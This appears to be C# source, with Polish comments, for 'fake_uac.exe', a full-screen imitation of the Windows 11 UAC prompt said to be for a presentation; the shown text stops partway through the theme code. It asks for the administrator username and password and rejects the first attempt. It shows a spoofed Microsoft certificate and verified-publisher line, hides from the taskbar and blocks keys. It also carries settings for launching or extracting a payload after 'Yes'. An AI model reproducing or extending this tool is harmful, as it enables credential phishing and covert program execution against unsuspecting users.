// =====================================================================
//  Styl: Windows 11 (Fluent, zaokrąglone rogi, dwukolorowe tło)
//
//  CO ROBI:
//   - odtwarza prawdziwy dźwięk UAC z Windowsa
//   - bierze aktualną tapetę pulpitu, przyciemnia ją i pokazuje jako tło
//     na całym ekranie (ikony, okna i pasek zadań nie są widoczne — tylko tapeta)
//   - pokazuje okno podobne do UAC z Windows 11
//   - po PIERWSZYM kliknięciu "Tak" pokazuje czerwony komunikat o błędnym
//     haśle i daje drugą próbę (jak prawdziwy Windows UAC)
//  JAK SKOMPILOWAĆ (w PowerShellu):
//   & "C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe" `
//     /target:winexe `
//     /r:System.Windows.Forms.dll /r:System.Drawing.dll /r:System.dll `
//     /out:fake_uac.exe fake_uac.cs
//
//  JAK WYJŚĆ Z PROGRAMU: naciśnij klawisz ESC.
//
//  STRUKTURA PLIKU (sekcje niżej):
//   1. USTAWIENIA           — teksty, kolory, wymiary, ikona (ZMIENIAJ TUTAJ)
//   2. STAN GLOBALNY        — pola statyczne (overlay, dialog, cache ikony)
//   3. START                — Main()
//   4. ZASOBY               — dźwięk UAC, wczytanie ikony
//   5. OVERLAY              — ściemniony pełen ekran z czerwonym paskiem
//   6. DIALOG               — okno UAC (budowanie)
//   7. POLA TEKSTOWE        — pomocnicze funkcje do pól
//   8. RYSOWANIE            — Paint handlery (ramki, ikona, linie)
//   9. AKCJE PRZYCISKÓW     — OnCancel, OnSubmit, ekran końcowy
//   10. GEOMETRIA           — zaokrąglone prostokąty (GraphicsPath)
//   + Klasa pomocnicza PlaceholderTextBox na samym końcu pliku
// =====================================================================

using System;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.IO;
using System.Media;
using System.Reflection;  // do odczytu dźwięku UAC osadzonego w .exe
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;
using Microsoft.Win32;    // do odczytu ścieżki aktualnej tapety z rejestru




using System.Diagnostics;


public class FakeUAC
{
    // ═══════════════════════════════════════════════════════════════════
    //  1. USTAWIENIA   —   ZMIENIAJ TUTAJ
    // ═══════════════════════════════════════════════════════════════════

    // ─── IKONA PROGRAMU ───────────────────────────────────────────
    // Zostaw null, żeby użyć domyślnej (żółta tarcza z "!").
    // Podaj ścieżkę do pliku PNG/JPG/ICO, żeby użyć własnej, np.:
    //     static string ICON_PATH = @"C:\Users\PC\Desktop\moja_ikona.png";
    static string ICON_PATH = null;
    static int    ICON_SIZE = 48;



    // >>>>> GŁÓWNY WŁĄCZNIK: true = blokada działa, false = blokada całkowicie wyłączona <<<<<
    public static readonly bool Wlaczona = true; //TUTAJBLOKADA


    // ─── TEKSTY WIDOCZNE W OKNIE ─────────────────────────────────
    static string TITLE_BAR      = "Kontrola konta użytkownika";
    static string QUESTION       = "Czy chcesz zezwolić tej aplikacji na\nwprowadzenie zmian na tym urządzeniu?";
    static string PROG_NAME      = "fake_uac.exe";
    // PUBLISHER to tylko NAZWA wydawcy (np. "Nieznany", "Microsoft Windows").
    // Prefix ("Zweryfikowany wydawca" / "Wydawca") dodawany jest automatycznie
    // w zależności od PUBLISHER_VERIFIED i języka.
    static string PUBLISHER      = "Nieznany";
    // true  = pokaż "Zweryfikowany wydawca: <nazwa>" (jak w prawdziwym UAC dla znanego publishera)
    // false = pokaż tylko "Wydawca: <nazwa>" (jak dla nieznanego publishera w prawdziwym UAC)
    static bool   PUBLISHER_VERIFIED = true;
    static string FILE_ORIGIN    = "Pochodzenie pliku: Dysk twardy w tym komputerze";
    static string DETAILS_LINK       = "Pokaż więcej szczegółów";
    static string DETAILS_LINK_HIDE  = "Ukryj szczegóły";
    static string CERT_LINK          = "Pokaż informacje o certyfikacie wydawcy";
    // Treść rozwijana po kliknięciu linku "Pokaż więcej szczegółów".
    // \r\n to nowa linia. Tu wstaw cokolwiek chcesz pokazać.
    static string DETAILS_TEXT       =
        "Lokalizacja programu:  \"C:\\Users\\PC\\Desktop\\fake-uac-prezentacja\\fake_uac.exe\"";

    // ─── USTAWIENIA CERTYFIKATU WYDAWCY ──────────────────────────
    static bool   SHOW_CERT_LINK   = true;
    static int    CERT_DELAY_MS    = 220;
    static string CERT_PURPOSES    = "Weryfikacja sprzętowych sterowników systemu Windows";
    static string CERT_ISSUED_TO   = "Microsoft Windows";
    static string CERT_ISSUED_BY   = "Microsoft Windows Production PCA 2011";
    static string CERT_VALID_FROM  = "4/16/2026";
    static string CERT_VALID_TO    = "10/17/2026";
    static string CERT_ROOT_CA     = "Microsoft Root Certificate Authority 2010";
    static string CERT_CHAIN_NODES = "";
    static string CERT_STATUS      = "Ten certyfikat jest prawidłowy.";
    static string CERT_SERIAL      = "330000059b7abc51a19e7124ab00010000059b";
    static string CERT_THUMBPRINT  = "dc91e564d5bc1e3a8e02d6a8711c48927518229d";
    static string CERT_DETAILS_DATA = "";
    static string PROMPT         = "Aby kontynuować, wprowadź nazwę użytkownika i hasło administratora.";
    static string USER_PLACE     = "Nazwa użytkownika";
    static string PASS_PLACE     = "Hasło";
    static string DOMAIN         = "Domena: PREZENTACJA";
    static string ERROR_MSG      = "Nazwa użytkownika lub hasło są niepoprawne.";
    static string YES_LABEL      = "Tak";
    static string NO_LABEL       = "Nie";

    // ─── WYMIARY OKNA DIALOGOWEGO ────────────────────────────────
    // Wymiary ustalone na podstawie zrzutów z VM (CMD light mode, 1475×874):
    // dialog zajmował 446×604 px — nasze wartości są bardzo blisko.
    static int DIALOG_W       = 460;   // szerokość okna (px)
    static int DIALOG_H       = 680;   // wysokość okna (px) — default = preset Długi (jak VM)
    static int CORNER         = 10;    // promień zaokrąglenia rogów
    static int TOP_BAND       = 140;   // wysokość szarego pasa u góry (default = Długi preset)
    static int BAR_H          = 44;    // wysokość dolnego paska z przyciskami
    static int DETAILS_EXTRA_H = 72;   // o ile urośnie okno po kliknięciu "Pokaż więcej szczegółów"

    // ─── OPÓŹNIENIE DŹWIĘKU UAC (ms) ─────────────────────────────
    // Dźwięk odtwarza się dopiero po tym czasie, żeby okno zdążyło się narysować.
    static int SOUND_DELAY_MS = 850;

    // ─── CZAS ZNIKNIĘCIA OKNA PO ZŁYM HAŚLE (ms) ──────────────────
    // Domyślnie 160 ms (krótkie zniknięcie jak w prawdziwym UAC). 0 = bez znikania.
    static int BLINK_DELAY_MS = 160;

    // ─── OPÓŹNIENIE OTWARCIA I ZAMKNIĘCIA PROGRAMU (ms) ───────────
    // Domyślnie 0 ms (od razu).
    static int OPEN_DELAY_MS = 0;
    static int CLOSE_DELAY_MS = 0;
    static int ALT_F4_CLOSE_DELAY_MS = 100;
    static int DIALOG_SHOW_DELAY_MS = 0;
    static int LAUNCH_DELAY_MS = 0;
    static int AUTO_CLOSE_SEC = 0;

    // ─── WŁASNE NADPISANIA TEKSTÓW, WYGLĄDU I DŹWIĘKU ────────────
    static string CUSTOM_QUESTION = "";
    static string CUSTOM_YES_LABEL = "";
    static string CUSTOM_NO_LABEL = "";
    static string CUSTOM_ERROR_MSG = "";
    static string CUSTOM_DETAILS_LINK = "";
    static int    CUSTOM_OVERLAY_ALPHA = -1;
    static string CUSTOM_ACCENT_HEX = "";
    static string CUSTOM_TOP_HEX = "";
    static string CUSTOM_BODY_HEX = "";
    static string CUSTOM_BAR_HEX = "";
    static string CUSTOM_TEXT_HEX = "";
    static string CUSTOM_LINK_HEX = "";
    static string CUSTOM_YES_BG_HEX = "";
    static string CUSTOM_YES_BRD_HEX = "";
    static string CUSTOM_YES_TEXT_HEX = "";
    static string CUSTOM_NO_BG_HEX = "";
    static string CUSTOM_NO_TEXT_HEX = "";
    static string CUSTOM_FIELD_BG_HEX = "";
    static string CUSTOM_FIELD_BRD_HEX = "";
    static string CUSTOM_FIELD_FOCUS_HEX = "";
    static string CUSTOM_FIELD_TEXT_HEX = "";
    static string CUSTOM_ERROR_HEX = "";
    static string CUSTOM_BORDER_HEX = "";
    static string UAC_SOUND_MODE = "default";

    // ─── WIDOCZNOŚĆ W PASKU ZADAŃ ────────────────────────────────
    // false = program NIE pokazuje się w pasku zadań (domyślnie — nie widać, że chodzi)
    // true  = pokazuje się jak normalna aplikacja
    static bool SHOW_IN_TASKBAR = false;

    // ─── MOTYW (jasny / ciemny / automatyczny) ───────────────────
    // "auto"  = wykryj z rejestru Windowsa (domyślnie), błąd = jasny
    // "light" = wymuś jasny
    // "dark"  = wymuś ciemny
    static string THEME_MODE = "auto";


    // 1 = od razu przy pierwszym "Tak" pokazuje ekran końcowy
    // 2 = pierwsze "Tak" daje błąd, drugie wyzwala demo (domyślnie)
    // 3 = dwa błędy, trzecie wyzwala, itd.
    static int MAX_ATTEMPTS = 2;

    // ─── TRYB "TYLKO HASŁO" / "SAMO TAK/NIE" ──────────────────────
    // false = pyta o nazwę użytkownika i hasło (domyślnie)
    // true  = pole nazwy jest wypełnione nazwą zalogowanego usera (readonly)
    //         i pyta tylko o hasło — jak prawdziwy Win11 UAC gdy jest jedno konto
    static bool PASSWORD_ONLY = false;
    // true  = wariant zgody bez pól logowania (tylko przyciski Tak / Nie)
    static bool CONSENT_ONLY  = false;

    // ─── POKAŻ LINIĘ "Domena: ..." ───────────────────────────────
    // true  = pokazuje "Domena: PREZENTACJA" pod polami (domyślnie)
    // false = bez tej linii (jak prawdziwy Win11 na kompie nie w domenie)
    static bool SHOW_DOMAIN = true;

    // ─── ZAWIJANIE DŁUGIEJ NAZWY PROGRAMU ─────────────────
    // true  = długa nazwa (np. "xampp-windows-x64-8.3.37-0-VC16-installer.exe") zawija się na następną linię
    // false = tekst jest obcinany jedną linią
    static bool WRAP_PROG_NAME = true;

    // ─── ODSTĘPY W OKNIE UAC (w pikselach) ─────────────────
    // Zmieniane przez kompilator w zależności od wybranego presetu:
    //   0 = Bieżący (obecny wygląd)
    //   1 = Oryginalny UAC (obliczone ze zrzutów z VM — więcej powietrza)
    //   2 = Customowy (wartości podane ręcznie w kompilatorze)
    // Defaultowe wartości = preset "Długi" (zgodne z VM 1:1)
    // Kompilator nadpisuje je na podstawie wybranego presetu w zakładce Odstępy.
    static int SPC_TOP_PAD         = 15;   // odstęp od szarego pasa do pierwszej treści
    static int SPC_AFTER_PROGNAME  = 16;   // gap po nazwie programu do linii wydawcy
    static int SPC_PUB_TO_ORIGIN   = 20;   // "Zweryfikowany wydawca" → "Pochodzenie pliku"
    static int SPC_ORIGIN_TO_LINK  = 46;   // "Pochodzenie pliku" → "Pokaż więcej szczegółów"
    static int SPC_LINK_TO_PROMPT  = 60;   // "Pokaż więcej szczegółów" → "Aby kontynuować..."
    static int SPC_PROMPT_HEIGHT   = 64;   // wysokość bloku "Aby kontynuować..." (dwie linie)
    static int SPC_LABEL_TO_FIELD  = 22;   // etykieta "Nazwa użytkownika" / "Hasło" → pole poniżej
    static int SPC_FIELD_HEIGHT    = 48;   // wysokość pola + odstęp do następnej etykiety
    static int SPC_PASS_TO_DOMAIN  = 50;   // pole hasła → linia "Domena:"

    // ─── POZYCJA OKNA DIALOGU NA EKRANIE ─────────────────────
    // WAŻNE: wartości są w PROCENTACH rozdzielczości ekranu, nie pikselach.
    // Dzięki temu okno wygląda tak samo na FHD, 2K, 4K i starszych ekranach.
    //   DIALOG_OFFSET_X_PCT = 0 → wyśrodkowane w poziomie
    //   DIALOG_OFFSET_Y_PCT = 5 → 5% wysokości ekranu poniżej środka (jak prawdziwy UAC)
    // Kompilator pozwala nadpisać te wartości lub wyłączyć offset całkowicie.
    static bool DIALOG_POS_CUSTOM   = false; // true = użyj poniższych wartości manualnie
    static int  DIALOG_OFFSET_X_PCT = 0;    // -50 do +50 (% szerokości ekranu od środka)
    static int  DIALOG_OFFSET_Y_PCT = 7;    // -50 do +50 (% wysokości ekranu od środka)
    // Pozycja wskaźnika POL/ENG — też w procentach rozdzielczości
    //   "default" = 4% od prawej, 5% od dołu (nasza wersja)
    //   "oryginal" = 6% od prawej, 7% od dołu (jak VM — nieco wyżej, w lewo)
    //   "custom"   = użyj LANG_IND_X_PCT / LANG_IND_Y_PCT
    static string LANG_IND_MODE    = "oryginal";
    static int    LANG_IND_X_PCT   = 4;    // odległość od prawej (% szerokości)
    static int    LANG_IND_Y_PCT   = 5;    // odległość od dolnej (% wysokości)

    // ─── JĘZYK OKNA (auto / pl / en) ──────────────────────────────
    // "auto" = wykryj z systemu (CurrentUICulture), nie-polski → angielski
    // "pl"   = wymuś polski
    // "en"   = wymuś angielski
    // Wpływa na: wszystkie teksty w oknie (tytuł, pytanie, przyciski, błąd)
    //            oraz wskaźnik POL/ENG w prawym dolnym rogu ekranu
    static string LANG_MODE = "auto";

    // ─── TRYB KOLORU GÓRNEGO PASA ────────────────────────────────
    // "default" = zawsze szary pas (jak przy CMD, PowerShell — zweryfikowany
    //             wydawca Microsoft)
    // "beta"    = AUTOMATYCZNIE: jeśli wydawca zawiera "Nieznany"/"Unknown",
    //             pas robi się żółty/kremowy (jak prawdziwy Win11 UAC
    //             pokazuje przy niezweryfikowanym pliku, np. instalatorze
    //             XAMPP). W trybie dark żółty jest ciemniejszy.
    static string TOP_COLOR_MODE = "default";

    // Gdy TOP_COLOR_MODE = "custom", ten HEX decyduje o kolorze szarego pasa (light mode).
    // Format: "#RRGGBB" lub "RRGGBB". W dark mode kolor jest automatycznie przyciemniony.
    static string CUSTOM_TOP_COLOR_HEX = "#E7E7E7";

    // ─── PRESET STYLU OKNA UAC ────────────────────────────────────
    // "v1" = Preset 1 (niedokończony — poprzedni wygląd)
    // "v2" = Preset 2 (oryginalne UAC — domyślny: pytanie 3-liniowe dla nieznanego
    //        wydawcy, dopracowany dark mode, białe aktywne pole loginu w dark mode,
    //        żółty komunikat błędu w dark mode, angielskie "username")
    static string UI_PRESET = "v2";

    // ─── USTAWIENIA AWARYJNE (gdy auto-wykrywanie się nie uda) ────
    // Wywoływane TYLKO gdy *_MODE = "auto" i coś spowoduje wyjątek
    // (uszkodzony rejestr, brak klucza, egzotyczna wersja Windows itp.).
    // Ustawiane przez zakładkę "Zaawansowane" w kompilatorze.
    //   FALLBACK_LANG                = "pl" / "en"   (domyślnie polski)
    //   FALLBACK_THEME               = "light"/"dark"(domyślnie jasny)
    //   FALLBACK_TOP_COLOR           = "default"/"beta"/"custom" (domyślnie szary)
    //   FALLBACK_CUSTOM_TOP_COLOR_HEX = "#RRGGBB" (gdy FALLBACK_TOP_COLOR = "custom")
    static string FALLBACK_LANG                 = "pl";
    static string FALLBACK_THEME                = "light";
    static string FALLBACK_TOP_COLOR            = "default";
    static string FALLBACK_CUSTOM_TOP_COLOR_HEX = "#E7E7E7";
    static string FALLBACK_PAYLOAD_ERR          = "silent"; // "silent" = zamknij po cichu, "message" = pokaż komunikat błędu
    static string PAYLOAD_ORIG_NAME             = "";       // Oryginalna nazwa pliku odpalanego po 'Tak' (np. "xamp.exe")
    static string PAYLOAD_BEHAVIOR              = "launch"; // "launch", "extract", "extract_launch", "extract_launch_msg"
    static string PAYLOAD_EXTRACT_MODE          = "suffix"; // "suffix", "prefix", "custom_name"
    static string PAYLOAD_EXTRACT_TEXT          = "_wypakowany";

    // ─── PALETA KOLORÓW ──────────────────────────────────────────
    // Wartości startowe = jasny motyw (dokładne RGB z prawdziwego Win11 UAC
    // — próbkowane piksel po pikselu z zrzutów z VM). LoadTheme() nadpisuje
    // je wartościami dla trybu ciemnego gdy trzeba.
    static Color TOP_GREY     = Color.FromArgb(231, 231, 231);  // pas górny — jak w prawdziwym UAC (CMD light)
    static Color WHITE_BODY   = Color.White;                    // korpus (w dark mode: ciemne tło)
    static Color BUTTONBAR    = Color.FromArgb(251, 251, 251);  // pasek przycisków — prawie biały
    static Color TEXT         = Color.FromArgb( 15,  15,  15);
    static Color TEXT_LABEL   = Color.FromArgb( 15,  15,  15);  // etykiety nad polami
    static Color LINK         = Color.FromArgb(  0, 103, 192);  // niebieski Fluent brand
    // ── POLA TEKSTOWE — zaokrąglone, z pełną ramką ──
    static Color FIELD_BG_NORMAL   = Color.White;                      // tło pola gdy nieaktywne
    static Color FIELD_BG_FOCUS    = Color.White;                      // tło pola gdy focus (Hasło / domyślne)
    static Color FIELD_BOX_BG_FOCUS   = Color.White;                   // tło pola Nazwa użytkownika gdy focus
    static Color FIELD_BORDER_NORMAL = Color.FromArgb(140, 140, 140);  // wyraźna szara ramka (było 180 — za słabo)
    static Color FIELD_BORDER_FOCUS  = Color.FromArgb(  0, 103, 192);  // niebieska ramka focus
    static Color FIELD_TEXT_NORMAL   = Color.FromArgb( 15,  15,  15);  // kolor tekstu w polu
    static Color FIELD_TEXT_FOCUS    = Color.FromArgb( 15,  15,  15);
    static Color FIELD_BOX_TEXT_FOCUS = Color.FromArgb( 15,  15,  15); // kolor tekstu Nazwa użytkownika gdy focus
    // ── PRZYCISKI ──
    static Color ACCENT       = Color.FromArgb(  0, 103, 192);  // "Nie" primary blue
    static Color ACCENT_TEXT  = Color.White;
    static Color BTN_SEC_BG   = Color.FromArgb(251, 251, 251);  // "Tak" tło (jak button bar)
    static Color BTN_SEC_BRD  = Color.FromArgb(220, 220, 220);  // subtelny obrys przy rest
    static Color BTN_SEC_BRD_HOVER = Color.FromArgb(160, 160, 160);  // mocniejszy przy hover
    static Color BTN_SEC_TEXT = Color.FromArgb( 15,  15,  15);  // "Tak" tekst
    // ── INNE ──
    static Color DIVIDER      = Color.FromArgb(220, 220, 220);  // bardzo subtelna linia podziału
    static Color DIALOG_EDGE  = Color.FromArgb(185, 185, 185);
    static Color ERROR_RED    = Color.FromArgb(159,  11,  11);
    // Kolor żółtego/kremowego pasa dla "beta" + nieznany wydawca
    // RGB z próbkowania prawdziwego UAC przy XAMPP instalatorze
    static Color TOP_YELLOW_LIGHT = Color.FromArgb(255, 244, 206);  // kremowy warning (light)
    static Color TOP_YELLOW_DARK  = Color.FromArgb( 70,  60,  40);  // ciemny kremowy (dark)
    // Promień zaokrąglenia pól tekstowych
    static int FIELD_RADIUS = 5;


    // ═══════════════════════════════════════════════════════════════════
    //  2. STAN GLOBALNY (pola statyczne)
    // ═══════════════════════════════════════════════════════════════════

    // Wyłączenie animacji przejść DWM (eliminuje podwójne ściemnianie / mruganie przy starcie)
    [DllImport("dwmapi.dll")]
    static extern int DwmSetWindowAttribute(IntPtr hwnd, int attr, ref int attrValue, int attrSize);

    static void DisableDwmTransitions(Form f)
    {
        try
        {
            int disable = 1;
            DwmSetWindowAttribute(f.Handle, 3 /* DWMWA_TRANSITIONS_FORCEDISABLED */, ref disable, sizeof(int));
        }
        catch { }
    }

    class BufferedForm : Form
    {
        public Func<bool, bool> CustomTabHandler;
        public BufferedForm()
        {
            DoubleBuffered = true;
            SetStyle(ControlStyles.AllPaintingInWmPaint | ControlStyles.UserPaint | ControlStyles.OptimizedDoubleBuffer, true);
            UpdateStyles();
        }
        protected override bool ProcessTabKey(bool forward)
        {
            if (CustomTabHandler != null && CustomTabHandler(forward))
                return true;
            return base.ProcessTabKey(forward);
        }
    }

    class FocusableLinkLabel : Label
    {
        public FocusableLinkLabel()
        {
            SetStyle(ControlStyles.Selectable, true);
            TabStop = true;
        }
        protected override bool IsInputKey(Keys keyData)
        {
            if (keyData == Keys.Enter || keyData == Keys.Return || keyData == Keys.Space)
                return true;
            return base.IsInputKey(keyData);
        }
    }

    class NoCapsBalloonTextBox : TextBox
    {
        const int EM_SHOWBALLOONTIP = 0x1503;
        const int EM_HIDEBALLOONTIP = 0x1504;
        const int WM_SETFOCUS = 0x0007;
        const int WM_KEYDOWN  = 0x0100;
        const int WM_KEYUP    = 0x0101;
        const int WM_CHAR     = 0x0102;
        const int WM_LBUTTONDOWN = 0x0201;

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        static extern IntPtr SendMessage(IntPtr hWnd, int msg, IntPtr wParam, IntPtr lParam);

        public void HideBalloonNow()
        {
            try
            {
                if (IsHandleCreated)
                    SendMessage(Handle, EM_HIDEBALLOONTIP, IntPtr.Zero, IntPtr.Zero);
            } catch { }
        }

        protected override void WndProc(ref Message m)
        {
            if (m.Msg == EM_SHOWBALLOONTIP)
            {
                m.Result = IntPtr.Zero;
                return;
            }
            base.WndProc(ref m);
            if (m.Msg == WM_SETFOCUS || m.Msg == WM_KEYDOWN || m.Msg == WM_KEYUP || m.Msg == WM_CHAR || m.Msg == WM_LBUTTONDOWN)
            {
                HideBalloonNow();
                try
                {
                    if (IsHandleCreated)
                        BeginInvoke((MethodInvoker)HideBalloonNow);
                } catch { }
            }
        }
    }

    class BufferedPanel : Panel
    {
        public BufferedPanel()
        {
            DoubleBuffered = true;
            SetStyle(ControlStyles.AllPaintingInWmPaint | ControlStyles.UserPaint | ControlStyles.OptimizedDoubleBuffer, true);
            UpdateStyles();
        }
    }

    static Form  overlay;           // nieprzezroczysty overlay zakrywający cały ekran
    static Form  dialog;            // samo okno UAC
    static Image iconImage  = null; // wczytana ikona (cache)
    static bool  iconChecked = false;

    // ─── Stan logowania, błędnych prób i "Więcej opcji" ───────────
    static int     attemptCount = 0;
    static bool    hasFailedAttempt    = false;  // true po pierwszej nieudanej próbie
    static bool    useDifferentAccount = true;   // true = pełne pola (start / "Użyj innego konta"), false = zablokowane konto DOMENA\user
    static bool    moreOptionsExpanded = false;  // true po kliknięciu "Więcej opcji"
    static string  selectedAccountText = "";     // np. "RUTKI\Administrator"

    static Panel   scrollArea;
    static Panel   contentPanel;
    static Panel   thinScrollBar;
    static int     scrollPos          = 0;
    static int     maxScrollPos       = 0;
    static bool    scrollThumbHover   = false;
    static bool    scrollThumbDrag    = false;
    static int     scrollDragStartY   = 0;
    static int     scrollDragStartPos = 0;
    static Panel   questionPanel;
    static Label   progNameLbl;
    static Panel   iconPanel;
    static Label   pubLbl;
    static Label   originLbl;
    static Label   promptLbl;
    static Label   userLblRef;
    static Panel   userWrapRef;
    static Label   clearUserBtn;
    static Label   selectedAccountLabel;
    static Label   passLblRef;
    static Panel   passWrapRef;
    static Label   eyeBtnRef;
    static Label   domainLbl;
    static Label   capsLockLbl;
    static Label   moreOptionsLink;
    static Panel   moreOptionsPanel;
    static Panel   accountCardBtn;
    static Panel   differentAccountBtn;
    static bool    accountCardHover    = false;
    static bool    differentCardHover  = false;
    static bool    hasIconGlobal       = false;
    static int     actualProgHGlobal   = 22;
    static int     baseDialogH         = 680;

    static TextBox fieldUser;
    static TextBox fieldPass;
    static Label   errorLabel;

    // ─── Stan rozwijanych "szczegółów" ────────────────────────────
    static bool      detailsShown = false;
    static Label     detailsLabel;
    static Label     certLinkLbl;
    static Label     moreLink;
    static Panel     buttonBarRef;


    // ═══════════════════════════════════════════════════════════════════
    //  3. START — punkt wejścia programu
    // ═══════════════════════════════════════════════════════════════════

    [STAThread]
    public static void Main()
    {


        Application.EnableVisualStyles();
                         
        




        // ZEWNĘTRZNY try-catch — nic nie może uwalić programu na prezentacji.
        // W najgorszym razie wyświetlamy komunikat zamiast cichego crasha.
        // Dodatkowo łapiemy unhandled exceptions z wątków UI i pozauiowych.
        try
        {
            AppDomain.CurrentDomain.UnhandledException += delegate(object s, UnhandledExceptionEventArgs e)
            {
                try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "fake_uac_crash.log"),
                    DateTime.Now + "  UNHANDLED: " + e.ExceptionObject + "\r\n"); }
                catch { }
            };
            Application.ThreadException += delegate(object s, System.Threading.ThreadExceptionEventArgs e)
            {
                try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "fake_uac_crash.log"),
                    DateTime.Now + "  UI: " + e.Exception + "\r\n"); }
                catch { }
                // NIE pokazujemy dialogu błędu — to by zniszczyło iluzję na prezentacji
            };

            try { Application.EnableVisualStyles(); } catch { }
            try { Application.SetCompatibleTextRenderingDefault(false); } catch { }

            if (OPEN_DELAY_MS > 0)
                try { System.Threading.Thread.Sleep(OPEN_DELAY_MS); } catch { }

            try { LoadLanguage(); } catch { /* zostaje polski */ }
            try { LoadTheme();    } catch { /* zostaje jasny */ }
            try { BuildOverlay(); } catch { /* bez overlay — awaryjny tryb poniżej */ }

            // Dźwięk UAC odtwarzamy z opóźnieniem — żeby okno zdążyło się narysować.
            // Timer odpala się raz po SOUND_DELAY_MS ms (ustawione w sekcji USTAWIENIA).
            try
            {
                Timer soundTimer = new Timer();
                soundTimer.Interval = Math.Max(1, SOUND_DELAY_MS);
                soundTimer.Tick += delegate(object s, EventArgs e)
                {
                    try { soundTimer.Stop(); soundTimer.Dispose(); } catch { }
                    PlayUacSound();
                };
                soundTimer.Start();
            }
            catch { /* bez dźwięku to też OK */ }

            if (overlay != null)
            {
                if (Wlaczona) KeyBlocker.Start();      
                Application.Run(overlay);
                KeyBlocker.Stop();
            }
            else
            {
                if (Wlaczona) KeyBlocker.Start();      
                try { PrepareDialog(); if (dialog != null) Application.Run(dialog); }
                catch { /* poddajemy się — ale bez crasha */ }
                KeyBlocker.Stop();
            }
        }
        catch
        {

        }









        KeyBlocker.Stop();


    }


    // ═══════════════════════════════════════════════════════════════════
    //  4. ZASOBY — dźwięk UAC i wczytywanie ikony
    // ═══════════════════════════════════════════════════════════════════

    // Wybór motywu (jasny / ciemny) oraz koloru górnego pasa (default / beta).
    //   THEME_MODE = "auto"  → odczyt z rejestru, błąd = jasny (domyślnie)
    //              = "light" → wymuszenie jasnego
    //              = "dark"  → wymuszenie ciemnego
    //   TOP_COLOR_MODE = "default" → zawsze szary pas
    //                  = "beta"    → żółty gdy wydawca zawiera "Nieznany"/"Unknown"
    // Jeśli wychodzi ciemny, nadpisuje paletę kolorów wartościami pod dark mode.
    // RGB dla trybu ciemnego sprawdzone piksel po pikselu z prawdziwego Win11 UAC.
    static bool isDark = false;  // zapamiętane dla paintowania wskaźnika POL/ENG
    static void LoadTheme()
    {
        bool dark = false;

        if (THEME_MODE == "dark")       dark = true;
        else if (THEME_MODE == "light") dark = false;
        else // "auto" lub cokolwiek innego → wykryj z systemu
        {
            bool detected = false;
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(
                    @"Software\Microsoft\Windows\CurrentVersion\Themes\Personalize"))
                {
                    if (key != null)
                    {
                        object val = key.GetValue("AppsUseLightTheme");
                        // Wartość rejestru: 0 = ciemny, 1 = jasny
                        if (val is int)
                        {
                            dark = ((int)val == 0);
                            detected = true;
                        }
                    }
                }
            }
            catch { /* ignoruj — zaraz użyjemy FALLBACK_THEME */ }

            if (!detected)
            {
                // Awaryjny motyw z Advanced w kompilatorze
                dark = (FALLBACK_THEME == "dark");
            }
        }

        isDark = dark;

        if (UI_PRESET == "v2")
        {
            BAR_H = 80;
            OVERLAY_DIM = 150;
        }
        else
        {
            BAR_H = 44;
            OVERLAY_DIM = 180;
        }
        if (CUSTOM_OVERLAY_ALPHA >= 0 && CUSTOM_OVERLAY_ALPHA <= 255)
            OVERLAY_DIM = CUSTOM_OVERLAY_ALPHA;

        if (dark)
        {
            if (UI_PRESET == "v2")
            {
                // Preset 2 (oryginalne UAC) — kolory z prawdziwych zrzutów Win11 dark mode
                TOP_GREY     = Color.FromArgb( 51,  51,  51);
                WHITE_BODY   = Color.FromArgb( 44,  44,  44);
                BUTTONBAR    = Color.FromArgb( 19,  19,  19);
                TEXT         = Color.FromArgb(255, 255, 255);
                TEXT_LABEL   = Color.FromArgb(255, 255, 255);
                LINK         = Color.FromArgb(153, 235, 255);
                FIELD_BG_NORMAL      = Color.FromArgb( 34,  34,  34);
                FIELD_BG_FOCUS       = Color.FromArgb( 34,  34,  34);  // pole Hasło przy focusie zostaje ciemne
                FIELD_BOX_BG_FOCUS   = Color.White;                   // pole Nazwa użytkownika przy focusie jest białe!
                FIELD_BORDER_NORMAL  = Color.FromArgb(120, 120, 120);
                FIELD_BORDER_FOCUS   = Color.FromArgb( 76, 194, 255);  // jasnoniebieski Fluent dark accent
                FIELD_TEXT_NORMAL    = Color.FromArgb(255, 255, 255);
                FIELD_TEXT_FOCUS     = Color.FromArgb(255, 255, 255);
                FIELD_BOX_TEXT_FOCUS = Color.FromArgb( 15,  15,  15);  // czarny tekst na białym polu Nazwa użytkownika
                ACCENT       = Color.FromArgb( 75, 191, 252);          // jasnoniebieski przycisk Nie (jak oryginał Win11)
                ACCENT_TEXT  = Color.FromArgb(  0,   0,   0);          // czarny tekst na przycisku Nie
                BTN_SEC_BG   = Color.FromArgb( 33,  33,  33);          // ciemniejszy przycisk Tak (jak oryginał Win11)
                BTN_SEC_BRD  = Color.FromArgb( 35,  35,  35);
                BTN_SEC_BRD_HOVER = Color.FromArgb( 80,  80,  80);
                DIVIDER      = Color.FromArgb( 42,  42,  42);
                DIALOG_EDGE  = Color.FromArgb( 75,  75,  75);
                ERROR_RED    = Color.FromArgb(252, 225,   0);          // żółty komunikat błędu w trybie ciemnym
                TOP_YELLOW_DARK = Color.FromArgb( 64,  51,  34);
            }
            else
            {
                // Preset 1 (niedokończony — poprzednia paleta dark mode)
                TOP_GREY     = Color.FromArgb( 55,  55,  55);
                WHITE_BODY   = Color.FromArgb( 44,  44,  44);
                BUTTONBAR    = Color.FromArgb( 44,  44,  44);
                TEXT         = Color.FromArgb(255, 255, 255);
                TEXT_LABEL   = Color.FromArgb(255, 255, 255);
                LINK         = Color.FromArgb(153, 235, 255);
                FIELD_BG_NORMAL      = Color.FromArgb( 26,  26,  26);
                FIELD_BG_FOCUS       = Color.FromArgb( 34,  34,  34);
                FIELD_BOX_BG_FOCUS   = Color.FromArgb( 34,  34,  34);
                FIELD_BORDER_NORMAL  = Color.FromArgb(120, 120, 120);
                FIELD_BORDER_FOCUS   = Color.FromArgb(  1, 121, 212);
                FIELD_TEXT_NORMAL    = Color.FromArgb(255, 255, 255);
                FIELD_TEXT_FOCUS     = Color.FromArgb(255, 255, 255);
                FIELD_BOX_TEXT_FOCUS = Color.FromArgb(255, 255, 255);
